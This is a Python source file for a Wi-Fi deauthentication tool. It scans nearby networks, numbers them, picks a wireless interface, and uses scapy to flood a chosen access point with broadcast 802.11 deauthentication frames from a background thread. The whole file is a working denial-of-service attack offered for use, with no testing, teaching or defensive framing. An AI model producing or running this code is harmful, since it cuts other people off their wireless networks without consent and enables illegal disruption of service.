import subprocess
import time
import threading
from scapy.all import *
from scapy.layers.dot11 import Dot11, Dot11Deauth, RadioTap
import sys
import platform

class WiFiDeauthTool:
    def __init__(self):
        self.is_running = False
        self.deauth_thread = None
        self.target_ap = None
        self.interface = None
        
    def discover_wifi(self):
        """Discover nearby WiFi networks and assign serial numbers"""
        wifi_dict = {}
        
        try:
            # Method 1: Using pywifi (cross-platform)
            try:
                import pywifi
                from pywifi import const
                
                wifi = pywifi.PyWiFi()
                iface = wifi.interfaces()[0]
                iface.scan()
                time.sleep(2)
                results = iface.scan_results()
                
                for i, network in enumerate(results, 1):
                    bssid = network.bssid
                    ssid = network.ssid if network.ssid else "Hidden Network"
                    signal = network.signal
                    wifi_dict[i] = {
                        'serial': i,
                        'bssid': bssid,
                        'ssid': ssid,
                        'signal': signal
                    }
                    
            except:
                # Method 2: Using system commands (Linux/Mac)
                if platform.system() == "Linux":
                    result = subprocess.run(['nmcli', '-t', '-f', 'SSID,BSSID,SIGNAL', 'dev', 'wifi'], 
                                          capture_output=True, text=True)
                    networks = result.stdout.strip().split('\n')
                    
                    for i, net in enumerate(networks, 1):
                        if net:
                            parts = net.split(':')
                            if len(parts) >= 3:
                                ssid = parts[0] if parts[0] else "Hidden Network"
                                bssid = parts[1]
                                signal = parts[2]
                                wifi_dict[i] = {
                                    'serial': i,
                                    'bssid': bssid,
                                    'ssid': ssid,
                                    'signal': signal
                                }
                
                elif platform.system() == "Darwin":  # macOS
                    result = subprocess.run(['/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport', '-s'], 
                                          capture_output=True, text=True)
                    lines = result.stdout.strip().split('\n')[1:]
                    
                    for i, line in enumerate(lines, 1):
                        if line.strip():
                            parts = line.split()
                            if len(parts) >= 3:
                                bssid = parts[1]
                                signal = parts[2]
                                ssid = ' '.join(parts[3:]) if len(parts) > 3 else "Hidden Network"
                                wifi_dict[i] = {
                                    'serial': i,
                                    'bssid': bssid,
                                    'ssid': ssid,
                                    'signal': signal
                                }
        
        except Exception as e:
            print(f"Error discovering networks: {e}")
            
        return wifi_dict
    
    def select_interface(self):
        """Select wireless interface for deauthentication"""
        try:
            if platform.system() == "Linux":
                result = subprocess.run(['iwconfig'], capture_output=True, text=True)
                lines = result.stdout.split('\n')
                interfaces = []
                
                for line in lines:
                    if 'IEEE 802.11' in line:
                        interface = line.split()[0]
                        interfaces.append(interface)
                
                if interfaces:
                    return interfaces[0]
                    
            elif platform.system() == "Darwin":
                result = subprocess.run(['networksetup', '-listallhardwareports'], 
                                      capture_output=True, text=True)
                lines = result.stdout.split('\n')
                
                for i, line in enumerate(lines):
                    if 'Wi-Fi' in line or 'AirPort' in line:
                        if i+1 < len(lines) and 'Device' in lines[i+1]:
                            interface = lines[i+1].split(': ')[1].strip()
                            return f"en{interface[-1]}"
        
        except Exception as e:
            print(f"Error finding interface: {e}")
            
        return None
    
    def deauthenticate(self, serial_number, wifi_dict, count=100):
        """Perform deauthentication attack on selected network"""
        try:
            if serial_number not in wifi_dict:
                return False, "Invalid serial number"
            
            target = wifi_dict[serial_number]
            self.target_ap = target['bssid']
            
            # Get interface
            self.interface = self.select_interface()
            if not self.interface:
                return False, "No wireless interface found"
            
            print(f"Starting deauthentication attack on {target['ssid']} ({target['bssid']})")
            print("Press Ctrl+C to stop...")
            
            # Create deauth packet
            dot11 = Dot11(addr1="ff:ff:ff:ff:ff:ff",  # Broadcast
                         addr2=self.target_ap,
                         addr3=self.target_ap)
            packet = RadioTap()/dot11/Dot11Deauth(reason=7)
            
            # Send packets
            for i in range(count):
                if not self.is_running:
                    break
                sendp(packet, iface=self.interface, count=10, verbose=0)
                time.sleep(0.1)
                
            return True, f"Attack completed on {target['ssid']}"
            
        except Exception as e:
            return False, f"Error during deauthentication: {e}"
    
    def start_deauth(self, serial_number, wifi_dict):
        """Start deauthentication in a separate thread"""
        if self.is_running:
            return False, "Attack already running"
        
        self.is_running = True
        self.deauth_thread = threading.Thread(
            target=self._deauth_worker,
            args=(serial_number, wifi_dict)
        )
        self.deauth_thread.daemon = True
        self.deauth_thread.start()
        return True, "Attack started"
    
    def _deauth_worker(self, serial_number, wifi_dict):
        """Worker function for continuous deauthentication"""
        while self.is_running:
            success, message = self.deauthenticate(serial_number, wifi_dict, count=50)
            if not success:
                print(f"Error: {message}")
                break
            time.sleep(1)
    
    def stop_deauth(self):
        """Stop the deauthentication attack"""
        self.is_running = False
        if self.deauth_thread:
            self.deauth_thread.join(timeout=2)
        return "Attack stopped"